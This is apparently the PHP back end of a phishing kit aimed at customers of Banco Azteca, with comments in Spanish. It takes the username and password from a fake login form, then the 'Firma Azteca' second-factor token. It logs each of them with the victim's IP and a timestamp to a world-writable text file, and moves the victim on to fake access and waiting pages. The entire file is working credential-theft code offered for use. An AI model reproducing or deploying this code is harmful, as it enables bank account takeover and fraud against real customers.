<?php
session_start();

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    
    // Capturar la IP real del cliente
    $ip_cliente = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'];
    if (strpos($ip_cliente, ',') !== false) {
        $ip_parts = explode(',', $ip_cliente);
        $ip_cliente = trim($ip_parts[0]);
    }

    // Usaremos un archivo fijo "datos.txt" en la misma carpeta del proyecto
    $ruta = "datos.txt";
    if (!file_exists($ruta)) {
        @file_put_contents($ruta, "");
        @chmod($ruta, 0777); // Dar permisos para que escriba sin llorar el servidor
    }

    // CASO A: Si es el formulario del Token / Firma Azteca
    if (isset($_POST['token_completo'])) {
        $token = trim($_POST['token_completo']);
        $usuario = $_SESSION['usuario'] ?? 'Desconocido';
        $clave = $_SESSION['clave'] ?? 'Desconocida';

        $registro = "Fecha: " . date("Y-m-d H:i:s") . " | IP: " . $ip_cliente . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Firma Azteca / Token: " . $token . " | Estado: Token Recibido\n";

        @file_put_contents($ruta, $registro, FILE_APPEND);

        header("Location: espera.php");
        exit();
    } 
    
    // CASO B: Si es el formulario de Usuario y Clave inicial
    else {
        $usuario = $_POST['usr'] ?? $_POST['usuario'] ?? $_POST['user'] ?? $_POST['correo'] ?? $_POST['username'] ?? 'Usuario Web';
        $clave = $_POST['pwd'] ?? $_POST['clave'] ?? $_POST['pass'] ?? $_POST['password'] ?? '********';

        // Guardar temporalmente en la sesión
        $_SESSION['usuario'] = $usuario;
        $_SESSION['clave'] = $clave;
        $_SESSION['ip'] = $ip_cliente;

        $registro = "Fecha: " . date("Y-m-d H:i:s") . " | IP: " . $ip_cliente . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Firma Azteca / Token: Pendiente | Estado: Pendiente Token\n";

        @file_put_contents($ruta, $registro, FILE_APPEND);

        header("Location: acces.php");
        exit();
    }
}
?>
